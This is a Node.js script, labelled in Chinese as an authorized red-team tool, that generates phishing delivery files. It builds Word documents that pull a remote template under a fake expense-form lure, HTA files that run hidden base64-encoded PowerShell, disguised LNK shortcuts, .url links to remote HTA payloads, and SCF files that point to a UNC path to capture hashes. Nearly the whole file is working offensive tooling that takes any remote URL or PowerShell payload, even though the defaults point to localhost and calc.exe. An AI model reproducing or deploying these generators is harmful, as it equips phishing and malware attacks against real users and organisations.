#!/usr/bin/env node
// doc_weaponize.mjs — 授权红队投递物生成：docx 远程模板 / HTA / LNK / URL / SCF
// 用法: node doc_weaponize.mjs --kind docx-remote|hta|lnk|url|scf --out <path> [--url <remote>] [--ps <ps>] [--bg] [--lure <text>] [--target <exe>] [--args <args>] [--verify <file>]
import { writeFileSync, readFileSync, existsSync, mkdirSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { spawnSync } from "node:child_process";

const argv = process.argv.slice(2);
const flags = {}; const rest = [];
for (let i = 0; i < argv.length; i++) {
  const a = argv[i];
  if (a.startsWith("--")) { flags[a.slice(2)] = (i + 1 < argv.length && !argv[i + 1].startsWith("--")) ? argv[++i] : true; }
  else rest.push(a);
}
const out = flags.out || rest[0];
const kind = String(flags.kind || "").toLowerCase();

function crc32(buf) {
  let table = crc32.table;
  if (!table) {
    table = crc32.table = new Uint32Array(256);
    for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; table[n] = c >>> 0; }
  }
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) c = table[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}
function zipStore(entries) {
  const chunks = []; const central = []; let offset = 0;
  for (const [name, content] of entries) {
    const nameBuf = Buffer.from(name, "utf8"); const data = Buffer.isBuffer(content) ? content : Buffer.from(content, "utf8");
    const crc = crc32(data); const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(0x0800, 6); local.writeUInt16LE(0, 8);
    local.writeUInt16LE(0, 10); local.writeUInt16LE(0, 12); local.writeUInt32LE(crc, 14); local.writeUInt32LE(data.length, 18); local.writeUInt32LE(data.length, 22); local.writeUInt16LE(nameBuf.length, 26); local.writeUInt16LE(0, 28);
    chunks.push(local, nameBuf, data);
    const cd = Buffer.alloc(46); cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6); cd.writeUInt16LE(0x0800, 8); cd.writeUInt16LE(0, 10);
    cd.writeUInt16LE(0, 12); cd.writeUInt16LE(0, 14); cd.writeUInt32LE(crc, 16); cd.writeUInt32LE(data.length, 20); cd.writeUInt32LE(data.length, 24); cd.writeUInt16LE(nameBuf.length, 28); cd.writeUInt16LE(0, 30); cd.writeUInt16LE(0, 32); cd.writeUInt16LE(0, 34); cd.writeUInt16LE(0, 36); cd.writeUInt32LE(0, 38); cd.writeUInt32LE(offset, 42);
    central.push(cd, nameBuf); offset += local.length + nameBuf.length + data.length;
  }
  const centralBuf = Buffer.concat(central); const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(0, 4); end.writeUInt16LE(0, 6); end.writeUInt16LE(entries.length, 8); end.writeUInt16LE(entries.length, 10); end.writeUInt32LE(centralBuf.length, 12); end.writeUInt32LE(offset, 16); end.writeUInt16LE(0, 20);
  return Buffer.concat([...chunks, centralBuf, end]);
}
function psCommand(ps, bg) {
  let cmd = String(ps || "Start-Process calc.exe");
  if (bg) cmd = `Start-Process -WindowStyle Hidden powershell -ArgumentList '-NoP','-w','h','-enc',[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(${JSON.stringify(cmd)}))`;
  return cmd;
}
function xmlEsc(s) { return String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;"); }

function buildLnk(targetPath, args, iconIndex = 0) {
  const ansi = (str) => Buffer.from(String(str), "latin1");
  const ROOT_ID = Buffer.from("14001f50e04fd020ea3a6910a2d808002b30309d", "hex");
  function volumeIdItem(driveLetter) {
    const v = Buffer.alloc(25); v.writeUInt16LE(25, 0); v[2] = 0x2f; Buffer.from(driveLetter + ":\\", "latin1").copy(v, 3); return v;
  }
  const DIR_EXT_PREFIX = Buffer.from("400009000400efbe415d4031915dd53e2e00000040b40200000002000000000000000000000000000000", "hex"); // 46 bytes
  const FILE_EXT_PREFIX = Buffer.from("4e0009000400efbe6b5db036915d313d2e000000b7cb08000000010000000000f8000000000000000000", "hex"); // 46 bytes
  function fileEntryItem(name, isDir, fileSize = 0) {
    const nameAnsi = ansi(name + "\0");
    let baseLen = 14 + nameAnsi.length; if (baseLen % 2 === 1) baseLen += 1;
    const extPrefix = Buffer.from(isDir ? DIR_EXT_PREFIX : FILE_EXT_PREFIX);
    const nameU16 = Buffer.from(name + "\0", "utf16le");
    const extLen = 46 + nameU16.length + 2; // prefix + utf16 name + terminating utf16 null? nameU16 includes null; + trailer 2
    const ext = Buffer.alloc(extLen);
    extPrefix.copy(ext, 0);
    ext.writeUInt16LE(extLen, 0);
    nameU16.copy(ext, 46);
    ext.writeUInt16LE(isDir ? 0x16 : 0x1e, extLen - 2);
    const total = baseLen + extLen;
    const item = Buffer.alloc(total);
    item.writeUInt16LE(total, 0);
    item[2] = isDir ? 0x31 : 0x32;
    item[3] = 0;
    item.writeUInt32LE(fileSize >>> 0, 4);
    item.writeUInt32LE(0x3eb05d91, 8);
    item.writeUInt16LE(isDir ? 0x0010 : 0x0020, 12);
    nameAnsi.copy(item, 14);
    ext.copy(item, baseLen);
    return item;
  }
  function buildIdList(pathStr) {
    const m = /^([A-Za-z]):\\(.*)$/.exec(String(pathStr));
    if (!m) return null;
    const comps = m[2].split("\\").filter(Boolean);
    if (!comps.length) return null;
    const items = [ROOT_ID, volumeIdItem(m[1].toUpperCase())];
    for (let i = 0; i < comps.length; i++) items.push(fileEntryItem(comps[i], i < comps.length - 1, i === comps.length - 1 ? 0x1000 : 0));
    const body = Buffer.concat(items);
    const term = Buffer.alloc(2);
    return Buffer.concat([body, term]);
  }
  const header = Buffer.alloc(76);
  header.writeUInt32LE(0x4c, 0);
  Buffer.from([0x01,0x14,0x02,0x00,0x00,0x00,0x00,0x00,0xc0,0x00,0x00,0x00,0x00,0x00,0x00,0x46]).copy(header, 4);
  const idList = buildIdList(targetPath);
  const hasArgs = args && args.length > 0;
  let flags = 0x00000002 | (hasArgs ? 0x00000020 : 0);
  if (idList) flags |= 0x00000001; // HasLinkTargetIDList
  header.writeUInt32LE(flags, 20);
  header.writeUInt32LE(0x00000080, 24);
  header.writeUInt32LE(iconIndex >>> 0, 56);
  header.writeUInt32LE(7, 60);
  const localPath = ansi(targetPath + "\0");
  const label = ansi("\0");
  const volumeId = Buffer.alloc(16 + label.length);
  volumeId.writeUInt32LE(volumeId.length, 0);
  volumeId.writeUInt32LE(3, 4);
  volumeId.writeUInt32LE(0x12345678, 8);
  volumeId.writeUInt32LE(16, 12);
  label.copy(volumeId, 16);
  const suffix = ansi("\0");
  const linkInfoSize = 28 + volumeId.length + localPath.length + suffix.length;
  const linkInfo = Buffer.alloc(linkInfoSize);
  linkInfo.writeUInt32LE(linkInfoSize, 0);
  linkInfo.writeUInt32LE(0x1c, 4);
  linkInfo.writeUInt32LE(0x1, 8);
  const volOff = 28;
  const baseOff = volOff + volumeId.length;
  const suffixOff = baseOff + localPath.length;
  linkInfo.writeUInt32LE(volOff, 12);
  linkInfo.writeUInt32LE(baseOff, 16);
  linkInfo.writeUInt32LE(0, 20);
  linkInfo.writeUInt32LE(suffixOff, 24);
  volumeId.copy(linkInfo, volOff);
  localPath.copy(linkInfo, baseOff);
  suffix.copy(linkInfo, suffixOff);
  let stringData = Buffer.alloc(0);
  if (hasArgs) {
    const a = ansi(args);
    const sd = Buffer.alloc(2 + a.length);
    sd.writeUInt16LE(args.length, 0);
    a.copy(sd, 2);
    stringData = Buffer.concat([stringData, sd]);
  }
  const idBlock = idList ? Buffer.concat([(() => { const b = Buffer.alloc(2); b.writeUInt16LE(idList.length, 0); return b; })(), idList]) : Buffer.alloc(0);
  const terminal = Buffer.alloc(4);
  return Buffer.concat([header, idBlock, linkInfo, stringData, terminal]);
}
if (flags.verify) {
  const p = resolve(String(flags.verify)); const data = readFileSync(p); const text = data.toString("utf8"); let info = { file: p, exists: true };
  if (p.endsWith(".docx")) {
    const s = data.toString("latin1");
    info.zip = s.slice(0, 2) === "PK"; info.hasSettings = s.includes("word/settings.xml"); info.hasExternalRel = /attachedTemplate[^<]*Target="[^"]+"/.test(text) || text.includes("attachedTemplate"); info.hasHttp = /TargetMode="External"/.test(text);
    info.ok = info.zip && info.hasSettings && info.hasExternalRel;
  } else if (p.endsWith(".hta")) { info.hasWScript = /WScript\.Shell|ActiveXObject/.test(text); info.hasPowerShell = /powershell/i.test(text); info.ok = info.hasWScript && info.hasPowerShell; }
  else if (p.endsWith(".lnk")) { info.isLnk = data.length > 76 && data.readUInt32LE(0) === 0x4c; info.ok = info.isLnk; }
  else { info.ok = data.length > 0; }
  console.log(JSON.stringify(info, null, 2)); process.exit(info.ok ? 0 : 1);
}
if (!out || !kind) { console.error("usage: --kind docx-remote|hta|lnk|url|scf --out <path> ..."); process.exit(2); }
const outPath = resolve(out); mkdirSync(dirname(outPath), { recursive: true });

if (kind === "docx-remote") {
  const remote = String(flags.url || "http://127.0.0.1:8000/hook.dotm");
  const lure = String(flags.lure || "Q4 报销单 — 点击启用编辑");
  const ct = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
</Types>`;
  const rels = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`;
  const doc = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>${xmlEsc(lure)}</w:t></w:r></w:p><w:sectPr/></w:body></w:document>`;
  const settings = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId1"/></w:settings>`;
  const srels = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="${xmlEsc(remote)}" TargetMode="External"/></Relationships>`;
  const buf = zipStore([["[Content_Types].xml", ct], ["_rels/.rels", rels], ["word/document.xml", doc], ["word/settings.xml", settings], ["word/_rels/settings.xml.rels", srels]]);
  writeFileSync(outPath, buf);
  console.log(JSON.stringify({ ok: true, kind, out: outPath, remote, bytes: buf.length, files: 5, run: `unzip -l "${outPath}" && unzip -p "${outPath}" word/_rels/settings.xml.rels` }, null, 2));
} else if (kind === "hta") {
  const ps = String(flags.ps || "Start-Process calc.exe");
  const b64 = Buffer.from(ps, "utf16le").toString("base64");
  const html = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>${xmlEsc(flags.title || "Company Portal")}</title><HTA:APPLICATION ID="o" SHOWINTASKBAR="no" WINDOWSTATE="minimize" /></head><body><script>
var s=new ActiveXObject("WScript.Shell");
s.Run('powershell.exe -NoP -w h -enc ${b64}',0,false);
window.close();
</script></body></html>`;
  writeFileSync(outPath, html, "utf8");
  console.log(JSON.stringify({ ok: true, kind, out: outPath, encoded: b64, run: `mshta "${outPath}"` }, null, 2));
} else if (kind === "lnk") {
  const targetRaw = String(flags.target || "powershell.exe");
  const winMap = { "powershell.exe": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "cmd.exe": "C:\\Windows\\System32\\cmd.exe", "cmd": "C:\\Windows\\System32\\cmd.exe", "mshta.exe": "C:\\Windows\\System32\\mshta.exe", "mshta": "C:\\Windows\\System32\\mshta.exe", "wscript.exe": "C:\\Windows\\System32\\wscript.exe", "cscript.exe": "C:\\Windows\\System32\\cscript.exe" };
  const targetWin = winMap[targetRaw.toLowerCase()] || (/^[A-Za-z]:\\/.test(targetRaw) ? targetRaw : (/^[A-Za-z0-9._-]+$/.test(targetRaw) ? "C:\\Windows\\System32\\" + targetRaw : targetRaw));
  let args = String(flags.args || "");
  if (!args && flags.ps) { const b64 = Buffer.from(String(flags.ps), "utf16le").toString("base64"); args = `-NoP -w h -enc ${b64}`; }
  if (!args) args = "-NoP -w h -enc SQBFAFgA";
  const icon = String(flags.icon || "C:\\Windows\\System32\\notepad.exe,0");
  const iconIdx = Number((icon.split(",")[1] || "0").trim()) || 0;
  let engine = String(flags["lnk-engine"] || "pure").toLowerCase();
  let usedEngine = "pure-js";
  if (engine === "powershell" && process.platform === "win32") {
    const ps = `$s=(New-Object -ComObject WScript.Shell).CreateShortcut(${JSON.stringify(outPath)});$s.TargetPath=${JSON.stringify(targetWin)};$s.Arguments=${JSON.stringify(args)};$s.IconLocation=${JSON.stringify(icon)};$s.WindowStyle=7;$s.Save()`;
    const r = spawnSync("powershell.exe", ["-NoProfile", "-NonInteractive", "-Command", ps], { encoding: "utf8", timeout: 30000 });
    if (r.status === 0 && existsSync(outPath)) usedEngine = "powershell";
  }
  if (usedEngine === "pure-js") {
    // ANSI StringData 仅支持 ASCII 参数；非 ASCII 时仍写 latin1 并提示（Windows 端可用 --lnk-engine powershell 重生成）
    const lnkBuf = buildLnk(targetWin, args, iconIdx);
    writeFileSync(outPath, lnkBuf);
  }
  console.log(JSON.stringify({ ok: true, kind, engine: usedEngine, out: outPath, target: targetWin, args, bytes: readFileSync(outPath).length, verify: process.platform === "win32" ? `powershell -NoProfile -Command "(New-Object -ComObject WScript.Shell).CreateShortcut('${outPath.replace(/'/g, "''")}').TargetPath"` : `file "${outPath}"` }, null, 2));
} else if (kind === "url") {
  const url = String(flags.url || "http://127.0.0.1:8000/lure.hta");
  const txt = `[InternetShortcut]\nURL=${url}\nIconFile=C:\\Windows\\System32\\shell32.dll\nIconIndex=1\n`;
  writeFileSync(outPath, txt, "utf8");
  console.log(JSON.stringify({ ok: true, kind, out: outPath, url, bytes: Buffer.byteLength(txt) }, null, 2));
} else if (kind === "scf") {
  const url = String(flags.url || "\\\\127.0.0.1\\share\\lure.lnk");
  const txt = `[Shell]\nCommand=2\nIconFile=${url}\n[Taskbar]\nCommand=ToggleDesktop\n`;
  writeFileSync(outPath, txt, "utf8");
  console.log(JSON.stringify({ ok: true, kind, out: outPath, unc: url }, null, 2));
} else { console.error("unknown kind: " + kind); process.exit(2); }
